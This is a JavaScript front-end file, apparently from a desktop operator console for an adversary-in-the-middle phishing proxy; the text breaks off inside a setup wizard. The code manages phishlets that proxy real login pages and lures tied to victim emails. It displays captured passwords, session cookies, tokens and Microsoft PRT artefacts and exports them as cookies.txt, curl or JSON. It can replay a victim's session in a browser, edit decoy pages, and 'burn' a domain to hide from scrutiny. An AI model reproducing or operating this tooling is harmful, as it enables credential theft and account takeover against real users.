'use strict';

// Renderer: vanilla DOM, no framework. All privileged work goes through
// `window.api` (preload). The renderer never computes a URL itself except to
// display one.

(function () {
  const $ = (sel) => document.querySelector(sel);
  const $$ = (sel) => Array.from(document.querySelectorAll(sel));

  const state = {
    status: null,
    sessions: [],
    selectedSession: null,
    detail: null,
    phishlets: { loaded: [], errors: [], files: [] },
    editor: { name: null, saved: '', dirty: false },
    lures: [],
    burn: null,
    log: [],
    engineLog: []
  };

  // ------------------------------------------------------------------ utils

  function esc(s) {
    return String(s === undefined || s === null ? '' : s)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;');
  }

  let toastTimer = null;
  // Coalescing state for the live sessions list. Without this every request
  // rebuilt the <li> list, which re-sorted under the cursor ("shaking").
  let sessionsRefreshTimer = null;
  let sessionsSig = '';
  function toast(message, bad) {
    const el = $('#toast');
    el.textContent = message;
    el.classList.toggle('bad', Boolean(bad));
    el.classList.add('show');
    if (toastTimer) clearTimeout(toastTimer);
    toastTimer = setTimeout(() => el.classList.remove('show'), 2600);
  }

  function relTime(ts) {
    if (!ts) return '-';
    const diff = Date.now() - ts;
    if (diff < 60_000) return `${Math.max(1, Math.round(diff / 1000))}s ago`;
    if (diff < 3_600_000) return `${Math.round(diff / 60_000)}m ago`;
    if (diff < 86_400_000) return `${Math.round(diff / 3_600_000)}h ago`;
    return new Date(ts).toLocaleDateString();
  }

  function clockTime(ts) {
    if (!ts) return '-';
    const d = new Date(ts);
    return d.toTimeString().slice(0, 8);
  }

  function fmtBytes(n) {
    if (!n) return '0';
    if (n < 1024) return `${n}B`;
    if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)}K`;
    return `${(n / 1048576).toFixed(1)}M`;
  }

  function truncate(s, n) {
    const v = String(s === undefined || s === null ? '' : s);
    return v.length > n ? `${v.slice(0, n)}\u2026` : v;
  }

  // ------------------------------------------------------------------- tabs

  $$('.tab').forEach((tab) => {
    tab.addEventListener('click', () => {
      $$('.tab').forEach((t) => t.classList.remove('active'));
      $$('.pane').forEach((p) => p.classList.remove('active'));
      tab.classList.add('active');
      $(`#pane-${tab.dataset.tab}`).classList.add('active');
      if (tab.dataset.tab === 'lures') renderLures();
      if (tab.dataset.tab === 'gateways') renderGateways();
      if (tab.dataset.tab === 'burn') refreshBurn();
      if (tab.dataset.tab === 'devicecode') { dcRefresh().then(renderDcConfig); dcEnsureTicker(); }
      if (tab.dataset.tab === 'log') renderLog();
    });
  });

  // ----------------------------------------------------------------- status

  function renderStatus() {
    const s = state.status;
    renderEngineButton();
    const dot = $('#engine-dot');
    const env = $('#env');
    if (!s || !s.started) {
      dot.className = 'dot dead';
      env.textContent = 'stopped';
      $('#ports').innerHTML = '';
      return;
    }
    dot.className = 'dot live';
    env.textContent = s.dbKind === 'sqlite' ? 'live' : `live (${s.dbKind} store)`;
    $('#ports').innerHTML = [
      `https <b>${s.httpsPort}</b>`,
      `http <b>${s.httpPort}</b>`,
      `live <b>${s.livePort || '-'}</b>`,
      `domain <b>${esc(s.baseDomain)}</b>`,
      `sessions <b>${s.sessions}</b>`
    ].join('');
  }

  // The header button is a toggle: it starts the engine when stopped and stops
  // it when running. It used to always say "Stop engine", so a stopped engine
  // had no way back up from the UI.
  function renderEngineButton() {
    const btn = $('#btn-engine');
    if (!btn) return;
    const running = !!(state.status && state.status.started);
    btn.textContent = running ? 'Stop engine' : 'Start engine';
    btn.dataset.state = running ? 'running' : 'stopped';
  }

  // --------------------------------------------------------------- sessions

  function renderSessions() {
    const list = $('#session-list');
    $('#session-count').textContent = state.sessions.length;
    if (state.sessions.length === 0) {
      if (sessionsSig === 'empty') return;
      sessionsSig = 'empty';
      list.innerHTML = '<li class="empty">No sessions yet. Send a lure.</li>';
      return;
    }
    // Only redraw when something structural changed. Re-rendering on every
    // relative-time tick replaced the whole list and made it jump; this keeps
    // the scroll position and any hovered row intact.
    const sig = `${state.selectedSession}::` + state.sessions
      .map((s) => `${s.id}:${s.status}:${s.creds_count}:${s.cookie_count}:${s.last_seen}`)
      .join('|');
    if (sig === sessionsSig) return;
    sessionsSig = sig;

    const scrollTop = list.scrollTop;
    list.innerHTML = state.sessions.map((s) => {
      const active = state.selectedSession === s.id ? 'active' : '';
      const badge = s.status === 'captured'
        ? '<span class="badge captured">captured</span>'
        : '<span class="badge open">open</span>';
      return `<li class="${active}" data-id="${esc(s.id)}">
        <div class="s-row">
          <span class="s-host">${esc(s.host || s.id.slice(0, 8))}</span>
          ${badge}
        </div>
        <div class="s-meta">
          <span>${esc(s.phishlet)}</span>
          <span>${s.creds_count} creds</span>
          <span>${s.cookie_count} cookies</span>
          <span>${relTime(s.last_seen)}</span>
        </div>
      </li>`;
    }).join('');
    list.scrollTop = scrollTop;

    list.querySelectorAll('li[data-id]').forEach((li) => {
      li.addEventListener('click', () => selectSession(li.dataset.id));
    });
  }

  async function selectSession(id) {
    state.selectedSession = id;
    renderSessions();
    const detail = await window.api.sessions.detail(id);
    state.detail = detail;
    renderDetail();
  }

  function renderDetail() {
    const panel = $('#session-detail');
    const d = state.detail;
    if (!d) {
      panel.innerHTML = '<div class="empty-state">Select a session to inspect credentials, cookies and exports.</div>';
      return;
    }

    const creds = Object.entries(d.credentials || {});
    const credHtml = creds.length === 0
      ? '<div class="muted small">No credentials captured yet.</div>'
      : `<div class="creds">${creds.map(([k, v]) => {
        const secret = /pass/i.test(k);
        return `<div class="cred${secret ? ' secret' : ''}">
          <span class="k">${esc(k)}</span>
          <span class="v">${esc(v)}</span>
          <button class="btn ghost small" data-copy="${esc(v)}">Copy</button>
        </div>`;
      }).join('')}</div>`;

    const cookies = d.latestCookies ? d.latestCookies.cookies : [];
    const cookieHtml = cookies.length === 0
      ? '<div class="muted small">No cookie snapshot yet.</div>'
      : `<table class="cookie-table">
          <thead><tr><th>Name</th><th>Value</th><th>Domain</th><th>Path</th><th>Flags</th></tr></thead>
          <tbody>${cookies.map((c) => {
            const flags = [];
            if (c.name.startsWith('__Host-')) flags.push('<span class="tag host">__Host-</span>');
            if (c.name.startsWith('__Secure-')) flags.push('<span class="tag secure">__Secure-</span>');
            if (c.secure) flags.push('<span class="tag">Secure</span>');
            if (c.httpOnly) flags.push('<span class="tag">HttpOnly</span>');
            const domain = c.domain || '<span class="muted">host-only</span>';
            return `<tr>
              <td>${esc(c.name)}</td>
              <td class="val" title="${esc(c.value)}">${esc(c.value)}</td>
              <td>${domain}</td>
              <td>${esc(c.path || '/')}</td>
              <td>${flags.join(' ') || '-'}</td>
            </tr>`;
          }).join('')}</tbody>
        </table>`;

    const tokens = d.captures.filter((c) => c.kind === 'token');
    const tokenHtml = tokens.length === 0 ? '' : `
      <div class="section">
        <h3>Tokens</h3>
        <div class="creds">${tokens.map((t) => `
          <div class="cred">
            <span class="k">${esc(t.name)}</span>
            <span class="v">${esc(t.value)}</span>
            <button class="btn ghost small" data-copy="${esc(t.value)}">Copy</button>
          </div>`).join('')}</div>
      </div>`;

    // Session artefacts (PRT, persistent-auth, device credentials) are listed
    // apart from one-off tokens: these are what make the session reusable.
    const artefacts = d.sessionArtefacts || [];
    const artefactsHtml = artefacts.length === 0 ? '' : `
      <div class="section">
        <h3>Session artefacts</h3>
        <div class="creds">${artefacts.map((a) => `
          <div class="cred secret">
            <span class="k">${esc(a.name)}</span>
            <span class="v" title="${esc(a.value)}">${esc(truncate(a.value, 72))}</span>
            <button class="btn ghost small" data-copy="${esc(a.value)}">Copy</button>
          </div>`).join('')}</div>
      </div>`;

    // Warnings the operator must read before trusting this session, e.g. a
    // Microsoft capture with no PRT.
    const warnings = d.warnings || [];
    const warningsHtml = warnings.length === 0 ? '' : `
      <div class="warnings">
        ${warnings.map((w) => `
          <div class="warning ${esc(w.level || 'warn')}">
            <div class="warning-head">
              <span class="warning-mark">${w.level === 'info' ? 'i' : '!'}</span>
              <strong>${esc(w.title)}</strong>
            </div>
            <p>${esc(w.detail)}</p>
            ${(w.missing || []).length ? `<div class="warning-missing">expected one of: ${w.missing.map(esc).join(', ')}</div>` : ''}
          </div>`).join('')}
      </div>`;

    panel.innerHTML = `
      <div class="detail-head">
        <div>
          <h2>${esc(d.host || d.id.slice(0, 8))}</h2>
          <div class="detail-sub">${esc(d.phishlet)} &middot; ${esc(d.id)} &middot; ${esc(d.status)}</div>
        </div>
        <div class="actions">
          <button class="btn" id="act-live">Open live session</button>
          <button class="btn ghost" id="act-live-copy" title="Copy the injector link - paste it into the browser container you want the jar planted in">Copy live link</button>
          <button class="btn ghost" id="act-cookies">Export cookies.txt</button>
          <button class="btn ghost" id="act-curl">Export curl</button>
          <button class="btn ghost" id="act-json">Copy JSON</button>
        </div>
      </div>

      ${warningsHtml}

      <div class="section">
        <h3>Context</h3>
        <dl class="kv">
          <dt>First seen</dt><dd>${new Date(d.first_seen).toLocaleString()}</dd>
          <dt>Last seen</dt><dd>${new Date(d.last_seen).toLocaleString()}</dd>
          <dt>Client IP</dt><dd>${esc(d.ip || '-')}</dd>
          <dt>Captures</dt><dd>${d.captures.length}</dd>
          <dt>Snapshot cookies</dt><dd>${cookies.length}</dd>
          <dt>User agent</dt><dd>${esc(d.user_agent || '-')}</dd>
          <dt>Referer</dt><dd>${esc(d.referer || '-')}</dd>
        </dl>
      </div>

      <div class="section">
        <h3>Credentials</h3>
        ${credHtml}
      </div>

      ${artefactsHtml}
      ${tokenHtml}

      <div class="section">
        <h3>Session cookies (snapshot ${d.latestCookies ? new Date(d.latestCookies.at).toLocaleTimeString() : 'n/a'})</h3>
        ${cookieHtml}
      </div>

      <div class="section">
        <h3>Capture timeline</h3>
        <table class="cookie-table">
          <thead><tr><th>Time</th><th>Kind</th><th>Name</th><th>Source</th><th>URL</th></tr></thead>
          <tbody>${d.captures.map((c) => `<tr>
            <td>${clockTime(c.at)}</td><td>${esc(c.kind)}</td><td>${esc(c.name)}</td>
            <td>${esc(c.source)}</td><td class="val" title="${esc(c.url)}">${esc(c.url)}</td>
          </tr>`).join('')}</tbody>
        </table>
      </div>
    `;

    panel.querySelectorAll('[data-copy]').forEach((btn) => {
      btn.addEventListener('click', async () => {
        await window.api.clipboard(btn.dataset.copy);
        toast('Copied');
      });
    });

    $('#act-live').addEventListener('click', async () => {
      try {
        const res = await window.api.sessions.openLive(d.id);
        toast(`Live link opened (${res.cookieCount} cookies, expires in ${Math.round(res.expiresInMs / 1000)}s)`);
      } catch (err) {
        toast(`Open live failed: ${err.message}`, true);
      }
    });

    $('#act-live-copy').addEventListener('click', async () => {
      try {
        const res = await window.api.sessions.liveLink(d.id);
        await window.api.clipboard(res.url);
        toast(`Live link copied (${res.cookieCount} cookies, valid ${Math.round(res.expiresInMs / 1000)}s) - paste it in the container you want`);
      } catch (err) {
        toast(`Copy live link failed: ${err.message}`, true);
      }
    });

    $('#act-cookies').addEventListener('click', async () => {
      try {
        const res = await window.api.sessions.export(d.id, 'cookies.txt');
        toast(`cookies.txt copied (${res.content.split('\n').filter((l) => l && !l.startsWith('#')).length} cookies)`);
      } catch (err) {
        toast(`Export failed: ${err.message}`, true);
      }
    });

    $('#act-curl').addEventListener('click', async () => {
      try {
        await window.api.sessions.export(d.id, 'curl');
        toast('curl command copied');
      } catch (err) {
        toast(`Export failed: ${err.message}`, true);
      }
    });

    $('#act-json').addEventListener('click', async () => {
      try {
        await window.api.sessions.export(d.id, 'json');
        toast('Session JSON copied');
      } catch (err) {
        toast(`Export failed: ${err.message}`, true);
      }
    });
  }

  async function refreshSessions() {
    state.sessions = await window.api.sessions.list({ limit: 200, offset: 0 });
    renderSessions();
    if (state.selectedSession) {
      state.detail = await window.api.sessions.detail(state.selectedSession);
      renderDetail();
    }
  }

  // Collapse bursts of refresh triggers (status ticks + captures) into one
  // refresh, so the list cannot thrash.
  function scheduleSessionsRefresh() {
    if (sessionsRefreshTimer) return;
    sessionsRefreshTimer = setTimeout(() => {
      sessionsRefreshTimer = null;
      refreshSessions();
    }, 400);
  }

  // -------------------------------------------------------------- phishlets

  async function refreshPhishlets() {
    state.phishlets = await window.api.phishlets.list();
    const list = $('#phishlet-list');
    const loaded = state.phishlets.loaded || [];
    list.innerHTML = loaded.length === 0
      ? '<li class="empty">No phishlets loaded.</li>'
      : loaded.map((p) => {
        const active = state.editor.name === p.name ? 'active' : '';
        return `<li class="${active}" data-name="${esc(p.name)}">
          <div class="s-row">
            <span class="s-host">${esc(p.name)}</span>
            <span class="badge">${p.hosts.length} hosts</span>
          </div>
          <div class="s-meta">
            <span>${p.captureCount} captures</span>
            <span>${esc(p.baseDomain)}</span>
          </div>
        </li>`;
      }).join('');

    list.querySelectorAll('li[data-name]').forEach((li) => {
      li.addEventListener('click', () => openPhishlet(li.dataset.name));
    });

    const errs = state.phishlets.errors || [];
    $('#phishlet-errors').innerHTML = errs.map((e) => `<div>${esc(e.message)}</div>`).join('');

    const select = $('#lure-phishlet');
    const current = select.value;
    select.innerHTML = loaded.map((p) => `<option value="${esc(p.name)}">${esc(p.name)}</option>`).join('');
    if (loaded.some((p) => p.name === current)) select.value = current;
  }

  async function openPhishlet(name) {
    if (state.editor.dirty && state.editor.name && !confirm('Discard unsaved changes?')) return;
    const file = await window.api.phishlets.read(name);
    state.editor.name = name;
    state.editor.saved = file.text;
    state.editor.dirty = false;
    $('#editor').value = file.text;
    $('#editor-title').textContent = file.file.replace(/^.*[\\/]/, '');
    $('#editor-dirty').textContent = '';
    $('#editor-status').textContent = '';
    $('#editor-status').className = 'editor-status';
    refreshPhishlets();
  }

  function markDirty() {
    if (!state.editor.name) return;
    const dirty = $('#editor').value !== state.editor.saved;
    state.editor.dirty = dirty;
    $('#editor-dirty').textContent = dirty ? 'unsaved' : '';
  }

  $('#editor').addEventListener('input', markDirty);

  $('#btn-save').addEventListener('click', async () => {
    if (!state.editor.name) return toast('No phishlet open', true);
    const res = await window.api.phishlets.save(state.editor.name, $('#editor').value);
    const status = $('#editor-status');
    if (res.ok) {
      state.editor.saved = $('#editor').value;
      state.editor.dirty = false;
      $('#editor-dirty').textContent = '';
      status.className = 'editor-status ok';
      status.textContent = `Saved and reloaded at ${new Date().toLocaleTimeString()}`;
      await refreshPhishlets();
      toast(`${state.editor.name} reloaded`);
    } else {
      status.className = 'editor-status bad';
      status.textContent = res.error;
      toast('Validation failed — not saved', true);
    }
  });

  $('#btn-revert').addEventListener('click', async () => {
    if (!state.editor.name) return;
    if (state.editor.dirty && !confirm('Discard unsaved changes?')) return;
    await openPhishlet(state.editor.name);
  });

  $('#btn-new-phishlet').addEventListener('click', async () => {
    const name = prompt('New phishlet name (lowercase, e.g. okta)');
    if (!name) return;
    const template = [
      `name: ${name}`,
      'target_domain: example.com',
      'proxy_hosts:',
      '  - phish_sub: login',
      '    orig_sub: login',
      '    domain: example.com',
      '    landing: /',
      'auth_urls:',
      '  - /login',
      'credential_keys:',
      '  username: username',
      '  password: password',
      'capture:',
      '  - name: username',
      '    kind: credential',
      '    where: body_form',
      '    path: username',
      '  - name: password',
      '    kind: credential',
      '    where: body_form',
      '    path: password',
      'inject_js: ""'
    ].join('\n');
    const res = await window.api.phishlets.create(template);
    if (!res.ok) return toast(res.error, true);
    await refreshPhishlets();
    await openPhishlet(name);
  });

  // ------------------------------------------------------------------ lures

  async function refreshLures() {
    state.lures = await window.api.lures.list();
    renderLures();
  }

  function renderLures() {
    const tbody = document.querySelector('#lure-table tbody');
    if (!tbody) return;
    tbody.innerHTML = state.lures.length === 0
      ? '<tr><td colspan="5" class="muted">No lures yet.</td></tr>'
      : state.lures.map((l) => {
        const url = l.url || `${l.target || '/'}?l=${l.token}`;
        return `<tr>
          <td>${esc(l.label || '-')}${l.email ? `<br><span class="muted">${esc(l.email)}</span>` : ''}</td>
          <td>${esc(l.phishlet || '-')}</td>
          <td class="url" title="Click Copy to put the full URL on the clipboard">${esc(url)}</td>
          <td>${l.uses}${l.maxUses ? ` / ${l.maxUses}` : ''}</td>
          <td>
            <button class="btn small" data-copylure="${esc(url)}">Copy</button>
            <button class="btn danger small" data-revoke="${esc(l.token)}">Revoke</button>
          </td>
        </tr>`;
      }).join('');

    tbody.querySelectorAll('[data-copylure]').forEach((btn) => {
      btn.addEventListener('click', async () => {
        await window.api.clipboard(btn.dataset.copylure);
        toast('Lure URL copied');
      });
    });
    tbody.querySelectorAll('[data-revoke]').forEach((btn) => {
      btn.addEventListener('click', async () => {
        await window.api.lures.revoke(btn.dataset.revoke);
        await refreshLures();
        toast('Lure revoked');
      });
    });
  }

  $('#btn-create-lure').addEventListener('click', async () => {
    const phishlet = $('#lure-phishlet').value;
    if (!phishlet) return toast('No phishlet loaded', true);
    const ttlHours = Number($('#lure-ttl').value) || 0;
    try {
      const lure = await window.api.lures.create({
        phishlet,
        path: $('#lure-path').value || '/',
        label: $('#lure-label').value || '',
        email: ($('#lure-email').value || '').trim(),
        maxUses: Number($('#lure-uses').value) || 0,
        ttlMs: ttlHours > 0 ? ttlHours * 3600 * 1000 : 0
      });
      $('#lure-output').textContent = lure.url;
      await window.api.clipboard(lure.url);
      await refreshLures();
      toast('Lure created and copied');
    } catch (err) {
      toast(`Create failed: ${err.message}`, true);
    }
  });

  // --------------------------------------------------------------- gateways
  async function renderGateways() {
    const box = $('#gateway-list');
    if (!box) return;
    let list = [];
    try { list = await window.api.gateways.list(); } catch (err) { box.innerHTML = `<p class="muted">${esc(err.message)}</p>`; return; }
    if (!list.length) {
      box.innerHTML = '<p class="muted">No gateways on this install.</p>';
      return;
    }
    box.innerHTML = list.map((g) => {
      const fields = g.fields || [];
      const body = fields.length
        ? `<div class="gw-fields">${fields.map((f) => `
            <label>${esc(f.key)}
              <input data-gw-field="${esc(f.key)}" value="${esc(g.vars[f.key] || '')}" placeholder="${esc(f.default)}" />
            </label>`).join('')}</div>
          <div class="gw-actions">
            <button class="btn small" data-gw-save="${esc(g.id)}">Save wording</button>
            <button class="btn ghost small" data-gw-reset="${esc(g.id)}">Reset</button>
          </div>`
        : `<p class="muted">This page has no editable fields.</p>
           <div class="gw-actions"><button class="btn small" data-gw-adopt="${esc(g.id)}">Make editable</button></div>`;
      return `<div class="gw" data-gw="${esc(g.id)}">
        <div class="gw-head">
          <b>${esc(g.name)}</b>
          <span class="muted">${esc(g.host)} &middot; ${g.hits} hit${g.hits === 1 ? '' : 's'}</span>
        </div>
        ${body}
        <details class="gw-raw">
          <summary>Edit HTML</summary>
          <p class="hint">Wrap any words in <code>{{name|original}}</code> to make them a field above. Saving prunes fields whose slot you removed.</p>
          <textarea data-gw-html spellcheck="false">${esc(g.html || '')}</textarea>
          <div class="gw-actions">
            <button class="btn small" data-gw-savehtml="${esc(g.id)}">Save HTML</button>
            <button class="btn ghost small" data-gw-previewhtml="${esc(g.id)}">Preview</button>
          </div>
        </details>
      </div>`;
    }).join('');

    box.querySelectorAll('[data-gw-save]').forEach((btn) => btn.addEventListener('click', async () => {
      const card = btn.closest('[data-gw]');
      const vars = {};
      card.querySelectorAll('[data-gw-field]').forEach((i) => { vars[i.dataset.gwField] = i.value; });
      try {
        await window.api.gateways.update(btn.dataset.gwSave, { vars });
        toast('Wording saved');
        renderGateways();
      } catch (err) { toast(`Save failed: ${err.message}`, true); }
    }));
    box.querySelectorAll('[data-gw-reset]').forEach((btn) => btn.addEventListener('click', async () => {
      try {
        await window.api.gateways.update(btn.dataset.gwReset, { vars: {} });
        toast('Reset to the page defaults');
        renderGateways();
      } catch (err) { toast(`Reset failed: ${err.message}`, true); }
    }));
    box.querySelectorAll('[data-gw-savehtml]').forEach((btn) => btn.addEventListener('click', async () => {
      const card = btn.closest('[data-gw]');
      const html = card.querySelector('[data-gw-html]').value;
      try {
        await window.api.gateways.update(btn.dataset.gwSavehtml, { html });
        toast('Page HTML saved');
        renderGateways();
      } catch (err) { toast(`Save failed: ${err.message}`, true); }
    }));
    box.querySelectorAll('[data-gw-previewhtml]').forEach((btn) => btn.addEventListener('click', async () => {
      const card = btn.closest('[data-gw]');
      const html = card.querySelector('[data-gw-html]').value;
      try {
        showPreview(await window.api.gateways.preview(btn.dataset.gwPreviewhtml, html));
      } catch (err) { toast(`Preview failed: ${err.message}`, true); }
    }));
    box.querySelectorAll('[data-gw-adopt]').forEach((btn) => btn.addEventListener('click', async () => {
      try {
        const r = await window.api.gateways.adopt(btn.dataset.gwAdopt);
        toast(r.changed ? 'Fields added — edit and save' : 'No known wording found on this page', !r.changed);
        renderGateways();
      } catch (err) { toast(`Failed: ${err.message}`, true); }
    }));
  }

  function showPreview(r) {
    const ov = document.createElement('div');
    ov.className = 'gw-pv';
    ov.innerHTML = '<div class="gw-pv-head"><b>Draft preview</b><span class="muted" data-pv-meta></span>' +
      '<span class="spacer"></span><button class="btn ghost small" data-pv-close>Close</button></div>' +
      '<div class="gw-pv-frame"><iframe sandbox="allow-scripts allow-forms allow-popups" referrerpolicy="no-referrer"></iframe></div>';
    ov.querySelector('iframe').srcdoc = r.html;
    ov.querySelector('[data-pv-meta]').textContent =
      r.bytes + ' B · ' + r.fields.length + ' field' + (r.fields.length === 1 ? '' : 's') +
      (r.fields.length ? ' · ' + r.fields.map((f) => f.key).join(', ') : '');
    ov.querySelector('[data-pv-close]').addEventListener('click', () => ov.remove());
    document.body.appendChild(ov);
  }

  // ------------------------------------------------------------------ burn
  function fmtDur(sec) {
    sec = Math.max(0, Math.round(Number(sec) || 0));
    const h = Math.floor(sec / 3600), m = Math.floor((sec % 3600) / 60), s = sec % 60;
    return (h ? h + ':' + String(m).padStart(2, '0') : String(m)) + ':' + String(s).padStart(2, '0');
  }

  async function refreshBurn() {
    try { state.burn = await window.api.burn.status(); } catch (err) { state.burn = { active: false }; }
    renderBurn();
  }

  function renderBurn() {
    const body = $('#burn-state');
    if (!body) return;
    const b = state.burn || { active: false, safe: true, ready: 0, inFlight: 0, revoked: 0 };
    const base = (state.status && state.status.baseDomain) || '';
    body.textContent = b.active
      ? `${base} is BURNING — new visitors are decoyed. ${b.safe ? 'Drained: safe to rotate.' : 'Draining: ' + fmtDur(b.secondsLeft) + ' left, ' + b.inFlight + ' session(s) in flight.'}`
      : `${base} is live. Burn revokes every open lure and decoys new visitors so in-flight logins finish before you rotate.`;
    const burn = $('#btn-burn');
    const unburn = $('#btn-unburn');
    if (burn) burn.hidden = !!b.active;
    if (unburn) unburn.hidden = !b.active;
    const kpis = $('#burn-kpis');
    if (kpis) {
      kpis.innerHTML = b.active
        ? `<span class="badge warn">drain ${b.safe ? 'safe' : fmtDur(b.secondsLeft)}</span>
           <span class="badge ok">${b.ready} ready to replay</span>
           <span class="badge ${b.inFlight ? 'warn' : ''}">${b.inFlight} in flight</span>
           <span class="badge">${b.revoked} lure(s) revoked</span>`
        : `<span class="badge ok">${state.sessions.filter((s) => s.ready).length} ready to replay</span>
           <span class="badge">${state.lures.length} open lure(s)</span>`;
    }
    const tb = $('#burn-lures') && $('#burn-lures tbody');
    if (tb) {
      tb.innerHTML = state.lures.length
        ? state.lures.map((l) => `<tr><td>${esc(l.label || '-')}</td><td>${l.uses}${l.maxUses ? ' / ' + l.maxUses : ''}</td></tr>`).join('')
        : '<tr><td colspan="2" class="muted small">No open lures.</td></tr>';
    }
  }

  $('#btn-burn').addEventListener('click', () => {
    if (!window.confirm('Burn the apex? Every open lure is revoked and new visitors are decoyed.')) return;
    window.api.burn.start({})
      .then(() => refreshLures())
      .then(refreshBurn)
      .then(() => toast('Apex burned — new visitors are decoyed'))
      .catch((err) => toast(`Burn failed: ${err.message}`, true));
  });
  $('#btn-unburn').addEventListener('click', () => {
    window.api.burn.end()
      .then(refreshBurn)
      .then(() => toast('Burn cleared — new visitors admitted again'))
      .catch((err) => toast(`Failed: ${err.message}`, true));
  });
  window.api.on('engine:burn', (report) => { state.burn = report || { active: false }; renderBurn(); });
  setInterval(() => {
    if (document.getElementById('pane-burn').classList.contains('active')) refreshBurn();
  }, 4000);

  // -------------------------------------------------------------------- log

  function statusClass(code) {
    if (!code) return '';
    if (code < 300) return 'ok';
    if (code < 400) return 'redirect';
    return 'bad';
  }

  function renderLog() {
    const el = $('#log');
    const rows = state.log.length ? state.log : state.engineLog.map((e) => ({
      at: Date.now(),
      method: '-',
      host: e.type || '',
      url: e.message || e.reason || '',
      status: 0,
      cloak: e
    }));
    if (!rows.length) {
      el.innerHTML = '<div class="muted small">No requests yet.</div>';
      return;
    }
    el.innerHTML = rows.map((r) => {
      const cloak = r.cloak ? `${r.cloak.gate || ''} ${r.cloak.decision || ''} ${r.cloak.reason || ''}`.trim() : '';
      return `<div class="log-row">
        <span class="t">${clockTime(r.at)}</span>
        <span class="m">${esc(r.method || '-')}</span>
        <span class="h">${esc(r.host || '')}</span>
        <span class="u" title="${esc(r.url)}">${esc(r.url)}</span>
        <span class="s ${statusClass(r.status)}">${r.status || '-'}</span>
        <span class="c" title="${esc(cloak)}">${esc(cloak)}</span>
      </div>`;
    }).join('');
  }

  async function refreshLog() {
    state.log = await window.api.log.recent();
    renderLog();
  }

  // ------------------------------------------------------------- lifecycle

  async function refreshAll() {
    state.status = await window.api.engine.status();
    renderStatus();
    await Promise.all([refreshSessions(), refreshPhishlets(), refreshLures(), refreshLog()]);
  }

  $('#btn-refresh').addEventListener('click', async () => {
    await refreshAll();
    toast('Refreshed');
  });

  $('#btn-engine').addEventListener('click', async () => {
    const btn = $('#btn-engine');
    const running = !!(state.status && state.status.started);
    btn.disabled = true;
    try {
      if (running) {
        await window.api.engine.stop();
        state.status = { started: false };
        toast('Engine stopped');
      } else {
        state.status = await window.api.engine.start();
        toast('Engine started');
        await refreshAll();
      }
    } catch (err) {
      toast(`Engine ${running ? 'stop' : 'start'} failed: ${err.message}`, true);
    } finally {
      btn.disabled = false;
      renderStatus();
    }
  });

  // Live events.
  let lastCaptureKey = '';
  let lastCaptureAt = 0;
  window.api.on('engine:status', (status) => {
    state.status = status;
    renderStatus();
    scheduleSessionsRefresh();
  });
  window.api.on('engine:sessions', (list) => {
    state.sessions = list;
    renderSessions();
  });
  window.api.on('engine:capture', (capture) => {
    const key = capture.hits.map((h) => h.name).join(',') + '@' + capture.phishlet;
    const now = Date.now();
    if (key !== lastCaptureKey || now - lastCaptureAt > 4000) {
      toast(`Captured ${capture.hits.map((h) => h.name).join(', ')} on ${capture.phishlet}`);
    }
    lastCaptureKey = key;
    lastCaptureAt = now;
    scheduleSessionsRefresh();
  });
  window.api.on('engine:request', (r) => {
    state.log.unshift(r);
    if (state.log.length > 300) state.log.length = 300;
    if (document.querySelector('#pane-log').classList.contains('active')) renderLog();
  });
  window.api.on('engine:phishlets', () => refreshPhishlets());
  window.api.on('engine:log', (entry) => {
    state.engineLog.push(entry);
    if (state.engineLog.length > 500) state.engineLog.shift();
    if (entry.type === 'error' || entry.type === 'phishlet-error') {
      toast(entry.message || entry.detail || 'engine error', true);
    }
  });

  // ---------------------------------------------------------------- wizard

  const wizard = {
    step: 1,
    total: 4,
    data: null,
    open: false,
    busy: false
  };

  async function loadWizard() {
    wizard.data = await window.api.setup.status();
    $('#wz-domain').value = wizard.data.baseDomain || '';
    $('#wz-http').value = wizard.data.httpPort || 8080;
    $('#wz-https').value = wizard.data.httpsPort || 8443;
    $('#wz-cert-mode').value = wizard.data.certMode || 'self-signed';
    $('#wz-challenge').value = wizard.data.acmeChallenge || 'http-01';
    $('#wz-email').value = wizard.data.acmeEmail || '';
    $('#wz-staging').checked = wizard.data.acmeStaging !== false;
    syncAcmeVisibility();
    renderWizardStep();
    renderWizardPhishlets();
  }

  function syncAcmeVisibility() {
    $('#wz-acme').hidden = $('#wz-cert-mode').value !== 'acme';
  }

  function wizardCheck(el, text, kind) {
    const node = $(el);
    node.textContent = text || '';
    node.className = `wizard-check${kind ? ` ${kind}` : ''}`;
  }

  function renderWizardStep() {
    $$('.wizard-page').forEach((p) => {
      p.hidden = Number(p.dataset.page) !== wizard.step;
    });
    $$('#wizard-steps .step').forEach((s) => {
      const n = Number(s.dataset.step);
      s.classList.toggle('active', n === wizard.step);
      s.classList.toggle('done', n < wizard.step);
    });
    $('#wz-back').disabled = wizard.step === 1;
    $('#wz-next').textContent = wizard.step === wizard.total ? 'Finish setup' : 'Next';
    $('#wz-next').disabled = Boolean(wizard.busy);
  }

  function renderWizardPhishlets() {
    const list = state.phishlets.loaded || [];
    $('#wz-phishlets').innerHTML = list.length === 0
      ? '<li><span>no phishlets loaded</span><span class="bad">check the Phishlets tab</span></li>'
      : list.map((p) => `<li><span>${esc(p.name)}</span><span class="muted">${p.hosts.length} hosts &middot; ${p.captureCount} captures</span></li>`).join('');
    wizardCheck('#wz-final-check',
      list.length ? `${list.length} phishlets will load (${list.map((p) => p.name).join(', ')})` : 'No phishlets loaded',
      list.length ? 'ok' : 'bad');
  }

  function currentDomain() {
    return ($('#wz-domain').value || '').trim().toLowerCase();
  }

  function currentPatch() {
    return {
      baseDomain: currentDomain(),
      httpPort: Number($('#wz-http').value),
      httpsPort: Number($('#wz-https').value),
      certMode: $('#wz-cert-mode').value,
      acmeChallenge: $('#wz-challenge').value,
      acmeEmail: $('#wz-email').value.trim(),
      acmeStaging: $('#wz-staging').checked
    };
  }

  async function validateWizardStep() {
    if (wizard.step === 1) {
      const res = await window.api.setup.save({ baseDomain: currentDomain() });
      if (!res.ok) {
        wizardCheck('#wz-domain-check', res.error, 'bad');
        return false;
      }
      wizardCheck('#wz-domain-check', res.warning || 'domain accepted', res.warning ? 'warn' : 'ok');
      return true;
    }
    if (wizard.step === 2) {
      const res = await window.api.setup.save({
        httpPort: Number($('#wz-http').value),
        httpsPort: Number($('#wz-https').value)
      });
      if (!res.ok) {
        wizardCheck('#wz-port-check', res.error, 'bad');
        return false;
      }
